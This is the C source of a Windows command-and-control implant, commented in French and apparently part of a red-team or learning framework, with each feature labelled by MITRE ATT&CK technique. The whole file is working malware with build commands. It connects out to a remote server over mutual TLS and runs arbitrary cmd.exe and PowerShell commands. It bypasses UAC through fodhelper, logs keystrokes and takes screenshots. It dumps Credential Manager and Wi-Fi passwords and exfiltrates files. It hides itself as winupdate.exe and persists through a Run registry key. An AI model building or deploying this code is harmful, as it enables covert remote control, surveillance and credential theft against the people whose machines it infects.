/*
 * implant.c — Implant C2 en C avec TLS mutuel (mTLS).
 *
 * Tourne sur Windows (compilé nativement avec MSYS2 MINGW64 ou cross-compilé
 * depuis Linux avec mingw-w64).
 *
 * Architecture :
 *   L'implant est le CLIENT TLS. Il se connecte au serveur C2 (c2_server.c)
 *   et attend des commandes. Les réponses sont renvoyées chiffrées via mTLS.
 *
 * Comportement :
 *   1. Fixe le CWD au dossier de l'exe (pour trouver .env et certs/).
 *   2. Charge la configuration depuis .env (IP, port, chemins des certs).
 *   3. Connexion TLS vers le C2 (retry toutes les 5s si indisponible).
 *   4. Boucle de commandes :
 *      - Reçoit une commande du C2 via TLS.
 *      - Exécute via cmd.exe, PowerShell, ou module interne.
 *      - Renvoie la sortie suivie du marqueur de fin "\x00END".
 *   5. Sur 'exit' : envoie "BYE" et ferme proprement.
 *   6. Sur déconnexion : reconnexion automatique après 5s.
 *
 * Commandes supportées :
 *   <commande>           — exécution via cmd.exe (T1059.003)
 *   ps <commande>        — exécution via PowerShell (T1059.001)
 *   elevate              — UAC bypass fodhelper auto (T1548.002)
 *   privesc <exe_path>   — UAC bypass fodhelper manuel (T1548.002)
 *   keylog_start         — démarre le keylogger (T1056.001)
 *   keylog_stop          — arrête le keylogger (T1056.001)
 *   keylog_dump          — récupère les frappes capturées (T1056.001)
 *   screenshot [path]    — capture d'écran -> PNG sur la cible (T1113)
 *   loot_scan            — liste les fichiers sensibles (T1005/T1555)
 *   loot_exfil <path>    — exfiltre un fichier via TLS (T1005)
 *   masquerade_install   — copie vers %APPDATA%\winupdate.exe, cache (T1036.003)
 *   masquerade_remove    — supprime la copie masquee
 *   masquerade_status    — etat de la copie masquee
 *   persist_install      — installe la persistance Registry Run Key (T1547.001)
 *   persist_remove       — supprime la persistance
 *   persist_status       — vérifie si la persistance est active
 *   loot_creds           — dump du Windows Credential Manager (T1555.004)
 *   loot_wifi            — extraction mots de passe Wi-Fi (T1552)
 *   exit                 — arrêt propre de l'implant
 *
 * Modes de compilation :
 *   Standard (nécessite .env + certs/ à côté de l'exe) :
 *     gcc -Wall -Wextra -DC2_IP=\"IP\" -DC2_PORT=PORT \
 *         -o implant.exe implant.c tls.c privesc.c \
 *         -lssl -lcrypto -lws2_32 -lgdi32 -lcrypt32 -lshell32 -static -s
 *
 *   Standalone (certs embarqués dans le binaire, zéro dépendance) :
 *     bash gen-embed.sh certs          # génère embedded_certs.h
 *     gcc -Wall -Wextra -DEMBED_CERTS -DC2_IP=\"IP\" -DC2_PORT=PORT \
 *         -o implant.exe implant.c tls.c privesc.c \
 *         -lssl -lcrypto -lws2_32 -lgdi32 -lcrypt32 -lshell32 -static -s
 *
 * MITRE ATT&CK :
 *   T1059.003 — Command and Scripting Interpreter: cmd.exe
 *   T1059.001 — Command and Scripting Interpreter: PowerShell
 *   T1548.002 — Abuse Elevation Control Mechanism: Bypass UAC
 *   T1113     — Screen Capture
 *   T1071.001 — Application Layer Protocol (HTTPS/TLS)
 *   T1573.001 — Encrypted Channel (mTLS)
 *   T1056.001 — Input Capture: Keylogging
 *   T1547.001 — Boot or Logon Autostart Execution: Registry Run Keys
 *   T1036.003 — Masquerading: Rename System Utilities (winupdate.exe)
 *   T1555.004 — Credentials from Password Stores: Windows Credential Manager
 *   T1552     — Unsecured Credentials (Wi-Fi saved passwords)
 */

#ifdef _WIN32
#include <windows.h> /* Sleep, DWORD, GetModuleFileNameA, MAX_PATH */
#else
#include <unistd.h> /* sleep (pour tests sur Linux) */
#endif

#include "../payloads/keylog.h"
#include "../payloads/loot.h"
#include "../payloads/masquerade.h"
#include "../payloads/persist.h"
#include "../payloads/screenshot.h"
#include "../payloads/shell.h"
#include "privesc.h"
#include "tls.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/* Mode standalone : les certificats sont embarqués dans le binaire
 * sous forme de tableaux d'octets (générés par gen-embed.sh).
 * Pas besoin de .env ni de certs/ sur la cible. */
#ifdef EMBED_CERTS
#include "embedded_certs.h"
#endif

/* IP et port du C2.
 * Priorité : macro compilation (-DC2_IP=...) > .env > défaut.
 * En mode standalone, seules les macros comptent. */
#ifndef C2_IP
#define C2_IP NULL
#endif
#ifndef C2_PORT
#define C2_PORT 0
#endif

#define BUFFER_SIZE 65536 /* taille max de la sortie d'une commande   */
#define CMD_SIZE 1024     /* taille max d'une commande reçue du C2    */
#define RETRY_DELAY 5     /* secondes entre les tentatives de reconnexion */

#define SEND_REPLY(c, buf, len) do {        \
    (buf)[(len)]     = '\x00';              \
    (buf)[(len) + 1] = 'E';                 \
    (buf)[(len) + 2] = 'N';                 \
    (buf)[(len) + 3] = 'D';                 \
    tls_send((c), (buf), (len) + 4);        \
} while (0)

/* ========================= Exécution de commandes ========================= */

/*
 * run_pipe — Exécute une commande via le shell et capture la sortie (stdout).
 *
 * Utilise _popen/popen pour lancer un processus fils et lire sa sortie
 * dans buf (jusqu'à buf_len-1 octets). Retourne le nombre d'octets lus.
 *
 * Portable : _popen sur Windows, popen sur Linux.
 */
static int run_pipe(const char *cmdline, char *buf, int buf_len) {
    FILE *fp;
    int total = 0;
    int n;

#ifdef _WIN32
    fp = _popen(cmdline, "r");
#else
    fp = popen(cmdline, "r");
#endif
    if (!fp) {
        const char *err = "[implant] Impossible d'executer la commande\r\n";
        int el = (int)strlen(err);
        if (el < buf_len) {
            memcpy(buf, err, el);
            total = el;
        }
        return total;
    }
    while ((n = (int)fread(buf + total, 1, (size_t)(buf_len - 1 - total), fp)) > 0) {
        total += n;
        if (total >= buf_len - 1)
            break;
    }
#ifdef _WIN32
    _pclose(fp);
#else
    pclose(fp);
#endif
    buf[total] = '\0';
    return total;
}

/* Exécute via cmd.exe — MITRE T1059.003 */
static int exec_cmd(const char *cmd, char *buf, int buf_len) { return run_pipe(cmd, buf, buf_len); }

/* Exécute via PowerShell — MITRE T1059.001
 * Flags : -NoProfile (pas de profil utilisateur), -NonInteractive,
 *         -ExecutionPolicy Bypass (ignore les restrictions de scripts). */
static int exec_ps(const char *cmd, char *buf, int buf_len) {
    char ps_cmd[CMD_SIZE + 128];
    snprintf(ps_cmd, sizeof(ps_cmd),
             "powershell.exe -NoProfile -NonInteractive "
             "-ExecutionPolicy Bypass -Command \"%s\"",
             cmd);
    return run_pipe(ps_cmd, buf, buf_len);
}

/* ========================= Point d'entrée ========================= */

int main(void) {
#ifdef _WIN32
    /* Fixe le CWD au dossier contenant l'exe.
     *
     * Problème résolu : quand l'implant est lancé via le UAC bypass
     * (fodhelper.exe), Windows le démarre avec CWD=C:\Windows\System32.
     * Du coup cfg_load(".env") et les chemins relatifs des certs échouent.
     *
     * Solution : GetModuleFileNameA retourne le chemin complet de l'exe,
     * on coupe après le dernier '\' pour obtenir le dossier, et on y
     * positionne le CWD avec SetCurrentDirectoryA. */
    {
        char path[MAX_PATH];
        DWORD len = GetModuleFileNameA(NULL, path, MAX_PATH);
        if (len > 0 && len < MAX_PATH) {
            char *sep = strrchr(path, '\\');
            if (sep) {
                *sep = '\0';
                SetCurrentDirectoryA(path);
            }
        }
    }
#endif

    /* Charge la configuration (.env) : SERVER_IP, SERVER_PORT, chemins certs.
     * En mode standalone (-DEMBED_CERTS), le .env est optionnel (les certs
     * sont dans le binaire), mais SERVER_IP peut encore être lu depuis .env. */
    cfg_load(".env");

    /* Résolution de l'IP et du port du C2.
     * Ordre de priorité :
     *   1. Macro de compilation (-DC2_IP="...")  → valeur fixée dans le binaire
     *   2. .env (SERVER_IP=...)                  → fichier de config sur la cible
     *   3. Défaut (127.0.0.1:4444)               → loopback pour tests */
    const char *ip = cfg_get("SERVER_IP", C2_IP ? C2_IP : "127.0.0.1");
    int port = C2_PORT ? C2_PORT : cfg_port();

    /* Initialisation réseau (WSAStartup sur Windows) */
    if (tls_init() != 0)
        return 1;

    /* === Boucle de connexion ===
     * Si le C2 est indisponible, l'implant réessaie toutes les RETRY_DELAY
     * secondes. Si la connexion est perdue, il se reconnecte. */
    for (;;) {
        /* Connexion TLS vers le C2.
         * Mode standard : charge les certs depuis les fichiers (certs/).
         * Mode standalone : charge les certs depuis les tableaux en mémoire. */
#ifdef EMBED_CERTS
        tls_conn *c =
            tls_connect_embedded(ip, port, embed_ca_crt, embed_ca_crt_len, embed_client_crt,
                                 embed_client_crt_len, embed_client_key, embed_client_key_len);
#else
        tls_conn *c = tls_connect(ip, port);
#endif
        if (!c) {
            /* C2 indisponible — attend avant de réessayer */
#ifdef _WIN32
            Sleep(RETRY_DELAY * 1000);
#else
            sleep(RETRY_DELAY);
#endif
            continue;
        }

        /* === Boucle de commandes ===
         * Reçoit une commande du C2, l'exécute, renvoie la sortie.
         * Chaque réponse se termine par le marqueur "\x00END" (4 octets)
         * pour que le C2 sache où s'arrête la sortie. */
        char cmd[CMD_SIZE];
        char buf[BUFFER_SIZE];
        int n;

        while ((n = tls_recv(c, cmd, sizeof(cmd) - 1)) > 0) {
            cmd[n] = '\0';

            /* exit — arrêt propre de l'implant */
            if (strcmp(cmd, "exit") == 0) {
#ifdef _WIN32
                keylog_stop();
#endif
                tls_send(c, "BYE", 3);
                tls_close(c);
                tls_cleanup();
                return 0;
            }

            /* elevate — élévation de privilèges automatique (T1548.002)
             *
             * L'implant détecte son propre chemin avec GetModuleFileNameA,
             * puis appelle privesc_uac_bypass() qui :
             *   1. Écrit le chemin dans la clé de registre HKCU ms-settings
             *   2. Lance fodhelper.exe (auto-elevate, pas de prompt UAC)
             *   3. fodhelper exécute l'implant en administrateur
             *   4. L'implant élevé se connecte au C2 → nouvelle session
             *
             * Le C2 détecte la nouvelle session et switch dessus. */
            if (strcmp(cmd, "elevate") == 0) {
#ifdef _WIN32
                char self[MAX_PATH];
                DWORD slen = GetModuleFileNameA(NULL, self, MAX_PATH);
                if (slen == 0 || slen >= MAX_PATH) {
                    const char *e = "[elevate] error — cannot resolve own path\r\n";
                    int elen = (int)strlen(e);
                    memcpy(buf, e, elen);
                    SEND_REPLY(c, buf, elen);
                    continue;
                }
                int rc = privesc_uac_bypass(self);
                int out_len;
                if (rc == 0)
                    out_len = snprintf(buf, BUFFER_SIZE - 4,
                                       "[elevate] success — %s launched as admin\r\n", self);
                else
                    out_len = snprintf(buf, BUFFER_SIZE - 4, "[elevate] error — code %d\r\n", rc);
                SEND_REPLY(c, buf, out_len);
#else
                const char *e = "[elevate] not supported on this platform\r\n";
                int elen = (int)strlen(e);
                memcpy(buf, e, elen);
                SEND_REPLY(c, buf, elen);
#endif
                continue;
            }

            /* privesc <exe_path> — UAC bypass manuel (T1548.002)
             * Comme 'elevate' mais avec un chemin spécifié par l'opérateur.
             * Utile pour lancer un autre binaire en admin. */
            if (strncmp(cmd, "privesc ", 8) == 0) {
#ifdef _WIN32
                const char *exe = cmd + 8;
                int rc = privesc_uac_bypass(exe);
                int out_len;
                if (rc == 0)
                    out_len = snprintf(buf, BUFFER_SIZE - 4,
                                       "[privesc] success — %s launched as admin "
                                       "via fodhelper UAC bypass\r\n",
                                       exe);
                else if (rc == -1)
                    out_len = snprintf(buf, BUFFER_SIZE - 4,
                                       "[privesc] error — registry write failed or "
                                       "exe not found: %s\r\n",
                                       exe);
                else if (rc <= -1000)
                    out_len = snprintf(buf, BUFFER_SIZE - 4,
                                       "[privesc] error — ShellExecuteEx fodhelper "
                                       "failed (GetLastError=%d)\r\n",
                                       -(rc + 1000));
                else
                    out_len = snprintf(buf, BUFFER_SIZE - 4,
                                       "[privesc] error — fodhelper launch failed "
                                       "(code %d)\r\n",
                                       rc);
                SEND_REPLY(c, buf, out_len);
#else
                const char *msg = "[privesc] not supported on this platform\r\n";
                int out_len = (int)strlen(msg);
                memcpy(buf, msg, out_len);
                SEND_REPLY(c, buf, out_len);
#endif
                continue;
            }

            /* masquerade_install — copie l'exe vers %APPDATA%\winupdate.exe (T1036.003)
             * Copie le binaire courant sous un nom systeme puis le masque.
             * Idempotent : une copie precedente est ecrasee. */
            if (strcmp(cmd, "masquerade_install") == 0) {
#ifdef _WIN32
                int mrc = masquerade_install();
                int out_len;
                if (mrc == 0) {
                    char mdest[MAX_PATH];
                    masquerade_dest_path(mdest, sizeof(mdest));
                    out_len = snprintf(buf, BUFFER_SIZE - 4,
                                       "[masquerade] installed — %s (hidden)\r\n", mdest);
                } else {
                    out_len = snprintf(buf, BUFFER_SIZE - 4,
                                       "[masquerade] error — copy failed (err %lu)\r\n",
                                       GetLastError());
                }
                SEND_REPLY(c, buf, out_len);
#else
                const char *msg = "[masquerade] not supported on this platform\r\n";
                int out_len = (int)strlen(msg);
                memcpy(buf, msg, out_len);
                SEND_REPLY(c, buf, out_len);
#endif
                continue;
            }

            /* masquerade_remove — supprime la copie masquee (T1036.003) */
            if (strcmp(cmd, "masquerade_remove") == 0) {
#ifdef _WIN32
                const char *msg = (masquerade_remove() == 0)
                                      ? "[masquerade] removed\r\n"
                                      : "[masquerade] error — delete failed\r\n";
#else
                const char *msg = "[masquerade] not supported on this platform\r\n";
#endif
                int out_len = (int)strlen(msg);
                memcpy(buf, msg, out_len);
                SEND_REPLY(c, buf, out_len);
                continue;
            }

            /* masquerade_status — etat de la copie masquee (T1036.003) */
            if (strcmp(cmd, "masquerade_status") == 0) {
#ifdef _WIN32
                const char *msg = masquerade_is_installed() ? "[masquerade] active\r\n"
                                                            : "[masquerade] not installed\r\n";
#else
                const char *msg = "[masquerade] not supported on this platform\r\n";
#endif
                int out_len = (int)strlen(msg);
                memcpy(buf, msg, out_len);
                SEND_REPLY(c, buf, out_len);
                continue;
            }

            /* persist_install — installe la persistance Registry Run Key (T1547.001) */
            if (strcmp(cmd, "persist_install") == 0) {
#ifdef _WIN32
                char pdest[MAX_PATH];
                int prc;
                const char *target_path;
                if (masquerade_dest_path(pdest, sizeof(pdest)) == 0 && masquerade_is_installed()) {
                    prc = persist_install_path(pdest);
                    target_path = pdest;
                } else {
                    char self[MAX_PATH];
                    GetModuleFileNameA(NULL, self, MAX_PATH);
                    prc = persist_install();
                    target_path = self;
                }
                int out_len;
                if (prc == 0)
                    out_len = snprintf(buf, BUFFER_SIZE - 4,
                                       "[persist] installed — %s\r\n", target_path);
                else
                    out_len = snprintf(buf, BUFFER_SIZE - 4,
                                       "[persist] error — registry write failed\r\n");
                SEND_REPLY(c, buf, out_len);
#else
                const char *msg = "[persist] not supported on this platform\r\n";
                int out_len = (int)strlen(msg);
                memcpy(buf, msg, out_len);
                SEND_REPLY(c, buf, out_len);
#endif
                continue;
            }

            /* persist_remove — supprime la persistance (T1547.001) */
            if (strcmp(cmd, "persist_remove") == 0) {
#ifdef _WIN32
                const char *msg = (persist_remove() == 0)
                                      ? "[persist] removed\r\n"
                                      : "[persist] error — registry delete failed\r\n";
#else
                const char *msg = "[persist] not supported on this platform\r\n";
#endif
                int out_len = (int)strlen(msg);
                memcpy(buf, msg, out_len);
                SEND_REPLY(c, buf, out_len);
                continue;
            }

            /* persist_status — vérifie si la persistance est active (T1547.001) */
            if (strcmp(cmd, "persist_status") == 0) {
#ifdef _WIN32
                const char *msg = persist_is_installed()
                                      ? "[persist] active — WinUpdate in HKCU\\...\\Run\r\n"
                                      : "[persist] not installed\r\n";
#else
                const char *msg = "[persist] not supported on this platform\r\n";
#endif
                int out_len = (int)strlen(msg);
                memcpy(buf, msg, out_len);
                SEND_REPLY(c, buf, out_len);
                continue;
            }

            /* loot_scan — liste les fichiers sensibles (T1005/T1555) */
            if (strcmp(cmd, "loot_scan") == 0) {
#ifdef _WIN32
                char *report = loot_scan();
                int out_len;
                if (report) {
                    out_len = (int)strlen(report);
                    if (out_len > BUFFER_SIZE - 5)
                        out_len = BUFFER_SIZE - 5;
                    memcpy(buf, report, out_len);
                    free(report);
                } else {
                    const char *e = "[loot] scan failed\r\n";
                    out_len = (int)strlen(e);
                    memcpy(buf, e, out_len);
                }
#else
                const char *msg = "[loot] not supported on this platform\r\n";
                int out_len = (int)strlen(msg);
                memcpy(buf, msg, out_len);
#endif
                SEND_REPLY(c, buf, out_len);
                continue;
            }

            /* loot_exfil <path> — exfiltre un fichier via TLS (T1005) */
            if (strncmp(cmd, "loot_exfil ", 11) == 0) {
#ifdef _WIN32
                const char *fpath = cmd + 11;
                long raw_size = 0;
                const char *err_msg = NULL;
                unsigned char *raw = loot_exfil(fpath, &raw_size, &err_msg);

                if (raw != NULL && raw_size > 0) {
                    /* Extrait le nom de fichier depuis le chemin */
                    const char *fname = strrchr(fpath, '\\');
                    if (!fname)
                        fname = strrchr(fpath, '/');
                    fname = fname ? fname + 1 : fpath;

                    int hdr_len = snprintf(buf, BUFFER_SIZE,
                                           "FILE:%s:%ld\n", fname, raw_size);
                    tls_send(c, buf, hdr_len);

                    long sent = 0;
                    while (sent < raw_size) {
                        int chunk = (raw_size - sent > BUFFER_SIZE)
                                        ? BUFFER_SIZE : (int)(raw_size - sent);
                        if (tls_send(c, raw + sent, chunk) <= 0)
                            break;
                        sent += chunk;
                    }
                    free(raw);
                    memcpy(buf, "\x00END", 4);
                    tls_send(c, buf, 4);
                } else {
                    const char *m = err_msg ? err_msg
                                            : "[loot] exfil error\r\n";
                    int out_len = (int)strlen(m);
                    memcpy(buf, m, out_len);
                    SEND_REPLY(c, buf, out_len);
                }
#else
                const char *msg = "[loot] not supported on this platform\r\n";
                int out_len = (int)strlen(msg);
                memcpy(buf, msg, out_len);
                SEND_REPLY(c, buf, out_len);
#endif
                continue;
            }

            /* screenshot [path] — capture d'écran en PNG (T1113)
             * Écrit le PNG sur la cible (rien de binaire sur le canal C2),
             * renvoie le chemin au C2. Path optionnel : défaut %TEMP%\shot.png. */
            if (strncmp(cmd, "screenshot", 10) == 0 &&
                (cmd[10] == '\0' || cmd[10] == ' ')) {
#ifdef _WIN32
                long raw_size = 0;
                const char *err_msg = NULL;
                unsigned char *raw = screenshot_capture_raw(&raw_size, &err_msg);

                if (raw != NULL && raw_size > 0) {
                    int hdr_len = snprintf(buf, BUFFER_SIZE,
                                           "FILE:screenshot.png:%ld\n", raw_size);
                    tls_send(c, buf, hdr_len);

                    long sent = 0;
                    while (sent < raw_size) {
                        int chunk = (raw_size - sent > BUFFER_SIZE)
                                        ? BUFFER_SIZE : (int)(raw_size - sent);
                        if (tls_send(c, raw + sent, chunk) <= 0)
                            break;
                        sent += chunk;
                    }
                    free(raw);
                    memcpy(buf, "\x00END", 4);
                    tls_send(c, buf, 4);
                } else {
                    const char *m = err_msg ? err_msg
                                            : "[screenshot] error\r\n";
                    int out_len = (int)strlen(m);
                    memcpy(buf, m, out_len);
                    SEND_REPLY(c, buf, out_len);
                }
#else
                const char *msg = "[screenshot] not supported on this platform\r\n";
                int out_len = (int)strlen(msg);
                memcpy(buf, msg, out_len);
                SEND_REPLY(c, buf, out_len);
#endif
                continue;
            }

            /* keylog_start — démarre le keylogger (T1056.001) */
            if (strcmp(cmd, "keylog_start") == 0) {
#ifdef _WIN32
                const char *msg = (keylog_start() == 0)
                    ? "[keylog] started\r\n"
                    : "[keylog] already running\r\n";
#else
                const char *msg = "[keylog] not supported on this platform\r\n";
#endif
                int out_len = (int)strlen(msg);
                memcpy(buf, msg, out_len);
                SEND_REPLY(c, buf, out_len);
                continue;
            }

            /* keylog_stop — arrête le keylogger (T1056.001) */
            if (strcmp(cmd, "keylog_stop") == 0) {
#ifdef _WIN32
                const char *msg = (keylog_stop() == 0)
                    ? "[keylog] stopped\r\n"
                    : "[keylog] not running\r\n";
#else
                const char *msg = "[keylog] not supported on this platform\r\n";
#endif
                int out_len = (int)strlen(msg);
                memcpy(buf, msg, out_len);
                SEND_REPLY(c, buf, out_len);
                continue;
            }

            /* keylog_dump — récupère les frappes capturées (T1056.001) */
            if (strcmp(cmd, "keylog_dump") == 0) {
                int out_len;
#ifdef _WIN32
                char *dump = keylog_dump();
                if (dump) {
                    out_len = (int)strlen(dump);
                    if (out_len > BUFFER_SIZE - 5)
                        out_len = BUFFER_SIZE - 5;
                    memcpy(buf, dump, out_len);
                    free(dump);
                } else {
                    const char *e = "[keylog] error\r\n";
                    out_len = (int)strlen(e);
                    memcpy(buf, e, out_len);
                }
#else
                const char *msg = "[keylog] not supported on this platform\r\n";
                out_len = (int)strlen(msg);
                memcpy(buf, msg, out_len);
#endif
                SEND_REPLY(c, buf, out_len);
                continue;
            }

            /* ps <commande> — exécution PowerShell (T1059.001) */
            if (strncmp(cmd, "ps ", 3) == 0) {
                int out_len = exec_ps(cmd + 3, buf, BUFFER_SIZE - 4);
                SEND_REPLY(c, buf, out_len);
                continue;
            }

            /* loot_creds — dump du Windows Credential Manager (T1555.004) */
            if (strcmp(cmd, "loot_creds") == 0) {
                char *out = loot_credentials();
                int out_len;

                if (out != NULL) {
                    out_len = (int)strlen(out);
                    if (out_len > BUFFER_SIZE - 5)
                        out_len = BUFFER_SIZE - 5;
                    memcpy(buf, out, out_len);
                    free(out);
                } else {
                    out_len = snprintf(buf, BUFFER_SIZE - 4,
                                       "[loot] error — out of memory\r\n");
                }
                buf[out_len] = '\x00';
                buf[out_len + 1] = 'E';
                buf[out_len + 2] = 'N';
                buf[out_len + 3] = 'D';
                tls_send(c, buf, out_len + 4);
                continue;
            }

            /* loot_wifi — extraction mots de passe Wi-Fi (T1552) */
            if (strcmp(cmd, "loot_wifi") == 0) {
                char *out = loot_wifi();
                int out_len;

                if (out != NULL) {
                    out_len = (int)strlen(out);
                    if (out_len > BUFFER_SIZE - 5)
                        out_len = BUFFER_SIZE - 5;
                    memcpy(buf, out, out_len);
                    free(out);
                } else {
                    out_len = snprintf(buf, BUFFER_SIZE - 4,
                                       "[loot] error — out of memory\r\n");
                }
                buf[out_len] = '\x00';
                buf[out_len + 1] = 'E';
                buf[out_len + 2] = 'N';
                buf[out_len + 3] = 'D';
                tls_send(c, buf, out_len + 4);
                continue;
            }

            /* sh <commande> — shell built-in natif via Win32 API (T1059)
             * Exécute des commandes système sans spawn de cmd.exe :
             * ls, cd, pwd, cat, write, del, mkdir, rmdir, cp, mv,
             * whoami, sysinfo, ps, netstat. Zéro processus créé. */
            if (strncmp(cmd, "sh ", 3) == 0) {
#ifdef _WIN32
                char *out = shell_execute(cmd + 3);
                int out_len;

                if (out != NULL) {
                    out_len = (int)strlen(out);
                    if (out_len > BUFFER_SIZE - 5)
                        out_len = BUFFER_SIZE - 5;
                    memcpy(buf, out, out_len);
                    free(out);
                } else {
                    out_len = snprintf(buf, BUFFER_SIZE - 4,
                                       "[sh] unknown built-in command — try 'sh help'\r\n");
                }
                SEND_REPLY(c, buf, out_len);
#else
                const char *msg = "[sh] not supported on this platform\r\n";
                int out_len = (int)strlen(msg);
                memcpy(buf, msg, out_len);
                SEND_REPLY(c, buf, out_len);
#endif
                continue;
            }

            /* Commande par défaut — exécution cmd.exe (T1059.003) */
            int out_len = exec_cmd(cmd, buf, BUFFER_SIZE - 4);

            /* Ajoute le marqueur "\x00END" (4 octets) en fin de payload.
             * Le C2 utilise ce marqueur pour détecter la fin de la réponse
             * et réafficher le prompt. */
            buf[out_len] = '\x00';
            buf[out_len + 1] = 'E';
            buf[out_len + 2] = 'N';
            buf[out_len + 3] = 'D';

            if (tls_send(c, buf, out_len + 4) <= 0)
                break; /* connexion perdue → sort de la boucle de commandes */
        }

        /* Connexion perdue — ferme et retente après RETRY_DELAY secondes */
        tls_close(c);
#ifdef _WIN32
        Sleep(RETRY_DELAY * 1000);
#else
        sleep(RETRY_DELAY);
#endif
    }
}
